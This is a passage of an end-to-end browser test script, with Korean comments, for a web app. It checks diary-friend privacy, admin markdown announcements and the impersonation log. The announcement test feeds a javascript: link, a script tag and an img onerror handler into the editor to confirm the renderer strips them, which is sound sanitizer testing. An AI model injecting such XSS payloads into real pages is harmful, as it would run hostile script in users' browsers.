      const redone = await local(); await sleep(1800); const savedRedo = await server();
      const want = ["paragraph:첫 줄 글 | bullet:", "paragraph:첫 줄 글 | paragraph:- ", "paragraph:첫 줄 글 | paragraph:", "paragraph:첫 줄 글"];
      ok(typed === "paragraph:첫 줄 글 | bullet:목록" && saved === typed && steps.join("#") === want.join("#") && caret[0] === "paragraph" && caret[1] === 5 && savedUndo === "paragraph:첫 줄 글" && redone === typed && savedRedo === typed && !errs.length,
        `${tv} · 일기 ⌘Z — ${steps.map((x) => x.split(" | ").length + "칸").join(" → ")} (${steps.join("#") === want.join("#") ? "한 단계씩" : steps.join(" # ")}) · 커서 ${caret.join(":")} · 저장 ${savedUndo === "paragraph:첫 줄 글"} · ⌘⇧Z 다시 ${redone === typed} · 저장 ${savedRedo === typed}${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · 일기 되돌리기 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑱ 일기 친구 — 아이디로 초대하고 상대가 수락한 사람끼리만 서로의 공개 일기를 봐요. 같은 팀이어도 친구가 아니면 서버가 막아요 (2026-10-19) ----------
    await sec("diary-friends", async () => {
    {
      errs = [];
      const sql = (c) => execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", c], { stdio: "ignore" });
      const ids = `(SELECT id FROM users WHERE username IN ('${user}', '${friend}', '${outsider}'))`;
      sql(`DELETE FROM diary_links WHERE a IN ${ids} OR b IN ${ids}`); // 차례마다 친구 없이 시작해요
      // outsider = 같은 팀이지만 일기 기능이 없는 사람
      sql(`DELETE FROM user_features WHERE feature = 'diary' AND user_id = (SELECT id FROM users WHERE username = '${outsider}')`);
      const day = await p.evaluate(() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
      const fc = await browser.newContext();
      const fid = (await (await fc.request.post(BASE + "/api/auth/login", { headers: H, data: { username: friend } })).json()).user.id;
      const myId = (await (await ctx.request.get(BASE + "/api/me", { headers: H })).json()).user.id;
      const of = async (c, who, d) => { const r = await c.request.get(BASE + `/api/diary/of?user=${who}&day=${d}`, { headers: H }); return r.ok() ? (await r.json()).diary : r.status(); };
      const frText = () => p.evaluate(() => document.querySelector("#dr-friends")?.textContent || "");
      if (tv === "컴퓨터") {
        // 친구가 없으면: 탭은 '내 일기' 하나 · 공개 스위치 없음(새 일기는 나만) · 같은 팀 친구도 403
        await go("#/diary", 2500);
        const p0 = await p.evaluate(() => ({ tabs: document.querySelectorAll(".dr-tabs [data-who]").length, share: !!document.querySelector("[data-share]") }));
        const empty = /아직 일기 친구가 없어요/.test(await frText()), s0 = await of(fc, myId, day);
        // '+ 일기 친구' → 초대 칸 · 아이디로 초대 → 수락 기다리는 중 (수락 전엔 여전히 403)
        await p.click("[data-invite-go]"); await sleep(600);
        const focused = await p.evaluate(() => document.activeElement?.id);
        await p.fill("#dr-invite-in", friend); await p.click("#dr-invite-b"); await sleep(1500);
        const wait = /수락 기다리는 중/.test(await frText()), s1 = await of(fc, myId, day);
        // 친구 화면: 받은 초대 띠 → 수락 → 탭 2개
        const fp = await fc.newPage(); await fp.goto(BASE + "/#/diary"); await sleep(2500);
        const inv = await fp.evaluate(() => /일기 친구 초대를 보냈어요/.test(document.querySelector(".dr-inv")?.textContent || ""));
        await fp.click(".dr-inv [data-accept]"); await sleep(1500);
        const ftabs = await fp.evaluate(() => ({ tabs: document.querySelectorAll(".dr-tabs [data-who]").length, inv: !!document.querySelector(".dr-inv") }));
        await fp.close();
        ok(p0.tabs === 1 && !p0.share && empty && s0 === 403 && focused === "dr-invite-in" && wait && s1 === 403 && inv && ftabs.tabs === 2 && !ftabs.inv && !errs.length,
          `${tv} · 일기 친구 없음 — 탭 ${p0.tabs} · 공개 스위치 ${p0.share} · 친구 ${s0} → 아이디로 초대 ${wait} (수락 전 ${s1}) → 친구 화면 초대 띠 ${inv} → 수락 후 탭 ${ftabs.tabs}${errs.length ? " — " + errs[0] : ""}`);
      } else {
        // 폰: 초대 · 수락은 API 로 (화면 흐름은 컴퓨터 차례에서 봐요)
        await ctx.request.post(BASE + "/api/diary/invite", { headers: H, data: { username: friend } });
        await fc.request.post(BASE + `/api/diary/invite/${myId}/accept`, { headers: H });
      }
      await go("#/diary", 2500);
      const pg = await p.evaluate(() => ({ dock: !!document.querySelector('[data-nav="diary"]'), tabs: document.querySelectorAll(".dr-tabs [data-who]").length, share: document.querySelector("[data-share]")?.getAttribute("aria-pressed"), grass: document.querySelectorAll(".dr-grass .g").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(pg.dock && pg.tabs === 2 && (tv === "컴퓨터" ? pg.share === "true" : pg.share != null) && pg.grass >= 365 && !pg.over && !errs.length, `${tv} · 일기 페이지 — 독 아이콘 ${pg.dock} · 탭 ${pg.tabs} · 새 일기 공개 ${pg.share} · 잔디 ${pg.grass}칸 · 가로 넘침 ${pg.over}${errs.length ? " — " + errs[0] : ""}`);
      if (tv === "컴퓨터") {
        const oc = await browser.newContext();
        await oc.request.post(BASE + "/api/auth/login", { headers: H, data: { username: outsider } });
        // 새 일기는 기본 공개 → 친구가 읽어요. 비공개로 바꾸면 날짜 · 비공개 표시만 (기분 · 글은 안 와요)
        await p.click(".diary-doc .nb-text"); await p.keyboard.type("모임 일기 검사"); await sleep(1800);
        const seen1 = await of(fc, myId, day);
        await p.click("[data-share]"); await sleep(1500);
        const seen2 = await of(fc, myId, day);
        // 지난 일기(공개 여부 없이 저장)는 비공개
        const past = new Date(Date.parse(day) - 2 * 864e5).toISOString().slice(0, 10);
        await ctx.request.put(BASE + "/api/diary", { headers: H, data: { day: past, body: "지난 일기", mood: 2 } });
        const seen3 = await of(fc, myId, past);
        ok(seen1?.body === "모임 일기 검사" && seen2?.private === true && seen2.body === undefined && seen2.mood === undefined && seen3?.private === true && seen3.body === undefined,
          `${tv} · 일기 공개 · 비공개 — 새 일기 친구가 읽음 ${seen1?.body === "모임 일기 검사"} · 비공개면 자물쇠만 ${seen2?.private === true && seen2.body === undefined} · 지난 일기 비공개 ${seen3?.private === true}`);
        // 친구 탭: 공개 일기는 글, 비공개로 바꾸면 자물쇠 (새로 고침해도 예전 글이 남지 않아요)
        await fc.request.put(BASE + "/api/diary", { headers: H, data: { day, body: "친구의 공개 일기", mood: 4, shared: true } });
        await go(`#/diary/u/${fid}/${day}`, 2500);
        const r1 = await p.evaluate(() => document.querySelector(".dr-body")?.textContent || "");
        await fc.request.put(BASE + "/api/diary", { headers: H, data: { day, body: "친구의 공개 일기", mood: 4, shared: false } });
        await p.reload(); await sleep(2500);
        const r2 = await p.evaluate(() => ({ lock: !!document.querySelector(".dr-lock"), body: !!document.querySelector(".dr-body") }));
        // 일기 친구가 아닌 사람: 일기는 누구나라 내 모임 목록은 200 · 서로의 일기는 403, 독 아이콘에 자물쇠 없음 · #/diary 는 그냥 일기 화면
        const s1 = (await oc.request.get(BASE + "/api/diary/circle", { headers: H })).status(), s2 = await of(oc, myId, day), s3 = await of(ctx, (await (await oc.request.get(BASE + "/api/me", { headers: H })).json()).user.id, day);
        const op = await oc.newPage(); await op.goto(BASE + "/#/diary"); await sleep(2500);
        const ov = await op.evaluate(() => ({ locked: !!document.querySelector('[data-nav="diary"].locked'), lockView: !!document.querySelector(".lock-view"), hash: location.hash }));
        ok(r1 === "친구의 공개 일기" && r2.lock && !r2.body && s1 === 200 && s2 === 403 && s3 === 403 && !ov.locked && !ov.lockView && !errs.length,
          `${tv} · 친구 탭 읽기 ${r1 === "친구의 공개 일기"} · 비공개 후 자물쇠 ${r2.lock && !r2.body} · 친구 아님 200/403/403 ${[s1, s2, s3].join("/")} · 자물쇠 없음 ${!ov.locked} · 일기 화면 ${!ov.lockView} (${ov.hash})${errs.length ? " — " + errs[0] : ""}`);
        // 끊기 → 탭 하나로 · 친구도 다시 403 · 초대도 아이디가 없으면 404
        await go("#/diary", 2000);
        p.once("dialog", (d) => d.accept());
        await p.click(`#dr-friends [data-unlink="${fid}"]`); await sleep(1500);
        const cut = await p.evaluate(() => document.querySelectorAll(".dr-tabs [data-who]").length), s4 = await of(fc, myId, day), s5 = await of(ctx, fid, day);
        const nobody = (await ctx.request.post(BASE + "/api/diary/invite", { headers: H, data: { username: "zzzzzz" + Date.now() } })).status();
        ok(cut === 1 && s4 === 403 && s5 === 403 && nobody === 404 && !errs.length, `${tv} · 일기 친구 끊기 — 탭 ${cut} · 서로 ${s4}/${s5} · 없는 아이디 초대 ${nobody}${errs.length ? " — " + errs[0] : ""}`);
        await oc.close();
      }
      await fc.close();
      sql(`DELETE FROM diary_links WHERE a IN ${ids} OR b IN ${ids}`);
    }
    });

    await ctx.close();
  }

  // ---------- 공지 마크다운 (컴퓨터 쪽을 돌릴 때만 — 공지는 모두가 같이 보는 것이라 두 실행이 같이 만지면 안 돼요): 관리자가 쓰고 미리보기 → 올리기 → 회원 띠에 제목 · 자세히 시트에 굵게 · 목록 · 안전한 링크 (스크립트는 안 돌아요) ----------
  if (VIEWPORTS.includes("desktop")) await section("announce", async () => {
    const adm = "t_e2a" + tag, sq = (q) => execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--json", "--command", q], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] });
    execFileSync("node", ["scripts/add-user.mjs", adm, "공지검사", "password1", "--team=" + TEAM, "--features=all"], { stdio: "ignore" });
    sq(`UPDATE users SET role = 'admin' WHERE username = '${adm}'`);
    const prev = JSON.parse(sq("SELECT id FROM announcements WHERE active = 1"))[0].results.map((x) => x.id);
    const ac = await browser.newContext({ viewport: { width: 1300, height: 900 } }), mc = await browser.newContext({ viewport: { width: 1300, height: 900 } });
    try {
      await ac.request.post(BASE + "/api/auth/login", { headers: H, data: { username: adm, password: "password1" } });
      await mc.request.post(BASE + "/api/auth/login", { headers: H, data: { username: user } });
      const ap = await ac.newPage(), errs = [];
      ap.on("pageerror", (e) => errs.push(e.message));
      // 올리기: 관리자 목록에 한 줄 더 생길 때까지 (정해진 sleep 대신) · 한 프레임 = 띠 배치가 끝날 때까지
      const post = async () => { const n = await ap.evaluate(() => document.querySelectorAll(".adm-ann-row").length); await ap.click(".adm-ann button:not([type])"); await ap.waitForFunction((n) => document.querySelectorAll(".adm-ann-row").length > n, n, { timeout: 8000 }).catch(() => {}); };
      const frame = (pg) => pg.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(() => r()))));
      await ap.goto(BASE + "/#/admin"); await ap.waitForSelector('.adm-tabs [data-tab="ann"]', { timeout: 15000 });
      await ap.click('.adm-tabs [data-tab="ann"]');
      await ap.waitForSelector(".adm-ann textarea", { state: "visible", timeout: 8000 });
      await ap.fill(".adm-ann textarea", "# 제목\n- **굵게** [링크](https://example.com)\n- [나쁜](javascript:alert(1))\n<script>window.__annX=1</script><img src=x onerror=\"window.__annX=2\">");
      await ap.click("[data-ann-pv]"); await ap.waitForSelector(".adm-ann-pv:not([hidden])", { timeout: 4000 }).catch(() => {});
      const pv = await ap.evaluate(() => { const el = document.querySelector(".adm-ann-pv"); return { h1: el.querySelector("h1")?.textContent, b: el.querySelector("li strong")?.textContent, script: !!el.querySelector("script,img") }; });
      ok(pv.h1 === "제목" && pv.b === "굵게" && !pv.script, `공지 미리보기 — 제목 ${pv.h1} · 굵게 ${pv.b} · 스크립트/이미지 없음 ${!pv.script}`);
      await post();
      const mp = await mc.newPage(); mp.on("pageerror", (e) => errs.push(e.message));
      await mp.addInitScript(() => { try { localStorage.removeItem("trio-ann-hidden"); } catch {} });
      await mp.goto(BASE + "/#/home"); await mp.waitForSelector(".ann-bar", { timeout: 8000 }).catch(() => {});
      const bar = await mp.evaluate(() => document.querySelector(".ann-bar span")?.textContent || "");
      await mp.click(".ann-bar .ann-more").catch(() => {}); await mp.waitForSelector(".ann-sheet .ann-md", { timeout: 4000 }).catch(() => {});
      const sh = await mp.evaluate(() => { const el = document.querySelector(".ann-sheet .ann-md"); const a = el?.querySelectorAll("a") || []; return { b: el?.querySelector("li strong")?.textContent, li: el?.querySelectorAll("li").length, links: [...a].map((x) => x.getAttribute("href") + "|" + x.target + "|" + x.rel), bad: !!el?.querySelector("script,img"), x: window.__annX }; });
      ok(bar.includes("제목") && !bar.includes("#") && sh.b === "굵게" && sh.li === 2 && sh.links.length === 1 && sh.links[0] === "https://example.com|_blank|noopener noreferrer" && !sh.bad && sh.x === undefined && !errs.length,
        `공지 띠 · 자세히 — 띠 "${bar}" · 굵게 ${sh.b} · 목록 ${sh.li} · 링크 ${sh.links.join(",")} · 스크립트 안 돎 ${sh.x === undefined && !sh.bad}${errs.length ? " — " + errs[0] : ""}`);
      // 예전 한 줄 공지는 그대로: 자세히 버튼 없이 글자만
      await ac.request.post(BASE + "/api/admin/announcements", { headers: H, data: { body: "그냥 한 줄 공지" } });
      await mp.reload(); await mp.waitForSelector(".ann-bar", { timeout: 8000 }).catch(() => {});
      const plain = await mp.evaluate(() => ({ t: document.querySelector(".ann-bar span")?.textContent, more: !!document.querySelector(".ann-bar:first-child .ann-more") }));
      ok(plain.t === "📢 그냥 한 줄 공지" && !plain.more, `한 줄 공지는 예전처럼 — "${plain.t}" · 자세히 ${plain.more}`);
      // 공지 사진: 관리자가 글상자에 붙여 넣기 → 미리보기에 보이고 → 올리기 → 회원 자세히에서 사진이 실제로 떠요
      if (await ap.evaluate(() => document.querySelector(".adm-ann textarea").hidden)) await ap.click("[data-ann-pv]");
      await ap.fill(".adm-ann textarea", "# 사진 공지\n");
      await ap.evaluate(async () => {
        const b64 = "iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAYAAACp8Z5+AAAAEklEQVR42mP8z8DwnwEJMBF2AwAk6gMBxyF5nQAAAABJRU5ErkJggg==";
        const bin = Uint8Array.from(atob(b64), (c) => c.charCodeAt(0)), dt = new DataTransfer();
        dt.items.add(new File([bin], "a.png", { type: "image/png" }));
        const ta = document.querySelector(".adm-ann textarea"); ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length);
        ta.dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
      });
      await ap.waitForFunction(() => /!\[\]\(\/api\/ann\/img\//.test(document.querySelector(".adm-ann textarea").value), null, { timeout: 8000 }).catch(() => {});
      const md = await ap.evaluate(() => document.querySelector(".adm-ann textarea").value);
      await ap.click("[data-ann-pv]"); await ap.waitForFunction(() => document.querySelector(".adm-ann-pv img")?.complete, null, { timeout: 5000 }).catch(() => {});
      const pvImg = await ap.evaluate(() => document.querySelector(".adm-ann-pv img.ann-img")?.naturalWidth || 0);
      ok(/!\[\]\(\/api\/ann\/img\/[0-9a-f-]+\.png\)/.test(md) && pvImg > 0, `공지 사진 붙여 넣기 → 미리보기 — 글 ${JSON.stringify(md)} · 너비 ${pvImg}`);
      await post();
      await mp.reload(); await mp.waitForSelector(".ann-bar", { timeout: 8000 }).catch(() => {});
      const thumb = await mp.evaluate(() => !!document.querySelector(".ann-bar:first-child img.ann-thumb"));
      await mp.click(".ann-bar:first-child .ann-more").catch(() => {});
      await mp.waitForFunction(() => document.querySelector(".ann-sheet img.ann-img")?.complete, null, { timeout: 5000 }).catch(() => {});
      const mImg = await mp.evaluate(() => { const im = document.querySelector(".ann-sheet img.ann-img"); return im ? { w: im.naturalWidth, mw: getComputedStyle(im).maxWidth } : null; });
      ok(mImg?.w > 0 && mImg.mw === "100%" && thumb && !errs.length, `회원 자세히에서 공지 사진 — 너비 ${mImg?.w} · max-width ${mImg?.mw} · 띠 썸네일 ${thumb}${errs.length ? " — " + errs[0] : ""}`);
      // 공지 여러 개: 관리자 화면에서 3개(하나는 사진) → 회원은 3줄로 쌓여 보이고 섬 · 체험 띠와 안 겹쳐요 (1280 · 390)
      sq(`UPDATE announcements SET active = 0`);
      await ap.reload(); await ap.waitForSelector('.adm-tabs [data-tab="ann"]', { timeout: 15000 }); await ap.click('.adm-tabs [data-tab="ann"]'); await ap.waitForSelector(".adm-ann textarea", { state: "attached", timeout: 8000 });
      const IMG = md.match(/\/api\/ann\/img\/[^)\s]+/)?.[0];
      for (const t of ["# 셋째 줄 공지\n본문", `# 사진 둘째\n![](${IMG})`, "첫째 한 줄 공지"]) {
        if (await ap.evaluate(() => document.querySelector(".adm-ann textarea").hidden)) await ap.click("[data-ann-pv]");
        await ap.fill(".adm-ann textarea", t); await post();
      }
      const rows = await ap.evaluate(() => [...document.querySelectorAll(".adm-ann-row .adm-ann-t")].map((x) => x.textContent));
      ok(rows.slice(0, 3).join("|") === "첫째 한 줄 공지|# 사진 둘째|# 셋째 줄 공지", `관리자 공지 목록 — ${rows.join(" | ")}`);
      const geo = async (pg) => pg.evaluate(() => {
        const r = (el) => el && el.getBoundingClientRect(), bars = [...document.querySelectorAll(".ann-stack .ann-bar")].map(r);
        const others = [r(document.querySelector("#timer.is-live")), r(document.querySelector(".trial-bar")), r(document.querySelector(".imp-bar"))].filter((x) => x && x.width);
        const hit = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom;
        const ov = bars.some((a, i) => bars.some((b, j) => i !== j && hit(a, b)) || others.some((o) => hit(a, o)));
        return { n: bars.length, ov, inView: bars.every((b) => b.left >= 0 && b.right <= innerWidth), texts: [...document.querySelectorAll(".ann-stack .ann-bar span")].map((x) => x.textContent), th: document.querySelectorAll(".ann-stack .ann-bar img.ann-thumb").length };
      });
      await mp.evaluate(() => { try { localStorage.removeItem("trio-ann-hidden2"); } catch {} });
      for (const w of [1280, 390]) {
        await mp.setViewportSize({ width: w, height: w > 500 ? 860 : 844 });
        await mp.reload(); await mp.waitForSelector(".ann-stack .ann-bar", { timeout: 8000 }).catch(() => {}); await frame(mp);
        // 집중 섬도 띄워 봐요 (있으면)
        await mp.evaluate(() => document.querySelector("#timer")?.classList.add("is-live")); await frame(mp);
        const g = await geo(mp);
        ok(g.n === 3 && !g.ov && g.inView && g.th === 1, `공지 3줄 쌓기 ${w}px — ${g.n}줄 · 겹침 ${g.ov} · 화면 안 ${g.inView} · 사진 썸네일 ${g.th}`);
        await mp.screenshot({ path: `/tmp/claude-501/ann-${w}.png`, clip: { x: 0, y: 0, width: w, height: 300 } });
      }
      await mp.click('.ann-stack .ann-bar:nth-child(1) .ann-x'); await mp.reload(); await mp.waitForSelector(".ann-stack .ann-bar", { timeout: 8000 }).catch(() => {}); await frame(mp);
      let g2 = await geo(mp);
      ok(g2.n === 2 && !g2.texts.some((t) => t.includes("첫째")), `하나 닫고 새로고침 → ${g2.n}줄 남음`);
      const firstId = JSON.parse(sq("SELECT id FROM announcements WHERE body = '첫째 한 줄 공지'"))[0].results[0].id;
      await ac.request.patch(BASE + "/api/admin/announcements/" + firstId, { headers: H, data: { body: "첫째 한 줄 공지 (고침)" } });
      await mp.reload(); await mp.waitForSelector(".ann-stack .ann-bar", { timeout: 8000 }).catch(() => {}); await frame(mp);
      g2 = await geo(mp);
      ok(g2.n === 3 && g2.texts.some((t) => t.includes("고침")), `고치면 닫았던 공지가 다시 떠요 → ${g2.n}줄`);
      await ac.request.patch(BASE + "/api/admin/announcements/" + firstId, { headers: H, data: { ends_at: Date.now() - 60000 } });
      await mp.reload(); await mp.waitForSelector(".ann-stack .ann-bar", { timeout: 8000 }).catch(() => {}); await frame(mp);
      g2 = await geo(mp);
      ok(g2.n === 2 && !g2.texts.some((t) => t.includes("첫째")), `끝나는 때가 지나면 안 보여요 → ${g2.n}줄${errs.length ? " — " + errs[0] : ""}`);
      // 4개 이상이면 3줄 + "+N개 더"
      await ac.request.post(BASE + "/api/admin/announcements", { headers: H, data: { body: "넷째" } });
      await ac.request.post(BASE + "/api/admin/announcements", { headers: H, data: { body: "다섯째" } });
      await mp.reload(); await mp.waitForSelector(".ann-rest", { timeout: 8000 }).catch(() => {});
      const rest = await mp.evaluate(() => document.querySelector(".ann-rest")?.textContent);
      await mp.click(".ann-rest").catch(() => {}); await mp.waitForFunction(() => document.querySelectorAll(".ann-stack .ann-bar").length > 3, null, { timeout: 3000 }).catch(() => {});
      const all = await mp.evaluate(() => document.querySelectorAll(".ann-stack .ann-bar").length);
      ok(rest === "+1개 더" && all === 4, `3줄 넘으면 "${rest}" → 펼치면 ${all}줄`);
    } finally {
      await ac.close(); await mc.close();
      sq(`UPDATE announcements SET active = 0 WHERE created_by = (SELECT id FROM users WHERE username = '${adm}')`);
      if (prev.length) sq(`UPDATE announcements SET active = 1 WHERE id IN (${prev.map((x) => `'${x}'`).join(",")})`);
      sq(`DELETE FROM announcements WHERE created_by = (SELECT id FROM users WHERE username = '${adm}')`);
      sq(`DELETE FROM users WHERE username = '${adm}'`);
    }
  });
  // ---------- 관리자 '대신 들어가기' 기록 탭 + 프로필 사진 주소(/api/avatar/…?v=) 그리기 (컴퓨터 · 폰) ----------
  await section("admin", async () => {
    const adm = "t_e2v" + tag, mem = "t_e2m" + tag, sq = (q) => execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--json", "--command", q], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] });
    execFileSync("node", ["scripts/add-user.mjs", adm, "기록검사", "password1", "--team=" + TEAM, "--features=all"], { stdio: "ignore" });
    execFileSync("node", ["scripts/add-user.mjs", mem, "들어갈사람", "password1", "--team=" + TEAM], { stdio: "ignore" });
    sq(`UPDATE users SET role = 'admin' WHERE username = '${adm}'`);
    const memId = JSON.parse(sq(`SELECT id FROM users WHERE username = '${mem}'`))[0].results[0].id;
    const PIC = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
    let runs = 0;
    try {
      for (const [w, h, tv] of [[1300, 900, "컴퓨터", "desktop"], [390, 844, "폰", "phone"]].filter((v) => VIEWPORTS.includes(v[3]))) {
        const ac = await browser.newContext({ viewport: { width: w, height: h }, serviceWorkers: "block" });
        try {
          await ac.request.post(BASE + "/api/auth/login", { headers: H, data: { username: adm, password: "password1" } });
          await ac.request.patch(BASE + "/api/me", { headers: H, data: { avatar: PIC } });
          // 들어갔다 나오기 = 기록 2줄 (시작 · 끝) — 다른 창(같은 관리자)에서
          const ic = await browser.newContext();
          await ic.request.post(BASE + "/api/auth/login", { headers: H, data: { username: adm, password: "password1" } });
          await ic.request.post(BASE + `/api/admin/users/${memId}/impersonate`, { headers: H });
          await ic.request.post(BASE + "/api/auth/unimpersonate", { headers: H }); await ic.close();
          const ap = await ac.newPage(), errs = [];
          ap.on("pageerror", (e) => errs.push(e.message));
          await ap.goto(BASE + "/#/admin"); await ap.waitForSelector('.adm-tabs [data-tab="imp"]', { timeout: 15000 });
          await ap.click('.adm-tabs [data-tab="imp"]'); await ap.waitForSelector(".adm-imp table", { timeout: 8000 });
          const imp = await ap.evaluate((m) => {
            const pane = document.querySelector('[data-pane="imp"]'), rows = [...pane.querySelectorAll("tbody tr")].filter((r) => r.textContent.includes("@" + m));
            return { shown: !pane.hidden, n: rows.length, kinds: rows.map((r) => r.querySelector(".adm-badge")?.textContent).join(","), over: document.documentElement.scrollWidth - innerWidth };
          }, mem);
          runs += 2; // 화면마다 들어갔다 나오기 한 번씩 → 기록이 2줄씩 늘어요 (새 것 먼저)
          ok(imp.shown && imp.n === runs && imp.kinds.startsWith("끝,시작") && imp.over <= 1 && !errs.length, `${tv} · 관리자 '대신 들어가기' 기록 탭 — ${imp.n}줄 (${imp.kinds}) · 가로 넘침 ${imp.over}px${errs.length ? " — " + errs[0] : ""}`);
          await ap.locator(".adm-imp").screenshot({ path: `${process.env.SHOT_DIR || "/tmp"}/admin-imp-${tv === "폰" ? "phone" : "desktop"}.png` }).catch(() => {});
          // 내 사진: 동그라미가 /api/avatar 주소로 그려지고, 그 주소가 실제 사진을 줘요
          const av = await ap.evaluate(async () => {
            const el = document.querySelector(".av.pic"), url = el && /url\(["']?([^"')]+)/.exec(el.style.getPropertyValue("--pic"))?.[1];
            const r = url ? await fetch(url) : null;
            return { url, status: r?.status, type: r?.headers.get("content-type"), cc: r?.headers.get("cache-control") };
          });
          ok(/^\/api\/avatar\/[\w-]+\?v=/.test(av.url || "") && av.status === 200 && av.type === "image/png" && /immutable/.test(av.cc || ""), `${tv} · 프로필 사진 — 주소로 그리고 1년 캐시 (${av.url ? "주소 OK" : "사진 없음"} · ${av.status} · ${av.cc})`);
        } finally { await ac.close(); }
      }
    } finally {
      sq(`DELETE FROM users WHERE username IN ('${adm}', '${mem}')`);
    }
  });
  // ---------- Silicon Valley Mafia (#/svm, 관리자만) — scripts/e2e-svm.mjs (컴퓨터 · 폰 · 회원은 안 보임) ----------
  await section("svm", () => svmE2E({ browser, BASE, H, ok, VIEWPORTS, TEAM, tag, member: user, aiMock }));
  // ---------- Psychology (#/psy, 기능 psy) — scripts/e2e-psy.mjs (컴퓨터 · 폰 · 기능 없는 회원은 안 보임) ----------
  await section("psy", () => psyE2E({ browser, BASE, H, ok, VIEWPORTS, TEAM, tag }));
  // ---------- 가벼운 첫 화면 — scripts/e2e-lazy.mjs (#/ 에서 무거운 화면 안 받기 · CDN 멈춰도 홈 · Dock 마다 처음 열기 · SW API 캐시) ----------
  await section("lazy-load", () => lazyE2E({ browser, BASE, H, ok, VIEWPORTS, TEAM, tag }));
  // ---------- CIM 실전 CBT 15회 (#/cim/exam/cbt) — scripts/e2e-cimcbt.mjs (세트 파일 · 풀기 · 이어서 · 제출 · 6일 플랜) ----------
  await section("cimcbt", () => cimCbtE2E({ browser, BASE, H, ok, VIEWPORTS, TEAM, tag }));
  ok(!csp.seen.length, `CSP 위반 ${csp.seen.length}건 (막는 규칙 · 시험 모드 · 돌린 구역 전부)${csp.seen.length ? "\n  " + [...new Set(csp.seen.map(csp.show))].slice(0, 20).join("\n  ") : ""}`);
} finally {
  await browser.close();
  try { cleanup(); } catch {}
}
console.log(fails ? `\n실패 ${fails}개` : "\n모두 통과");
process.exitCode = fails ? 1 : 0;
writeSummary({ script: "e2e", viewports: VIEWPORTS });
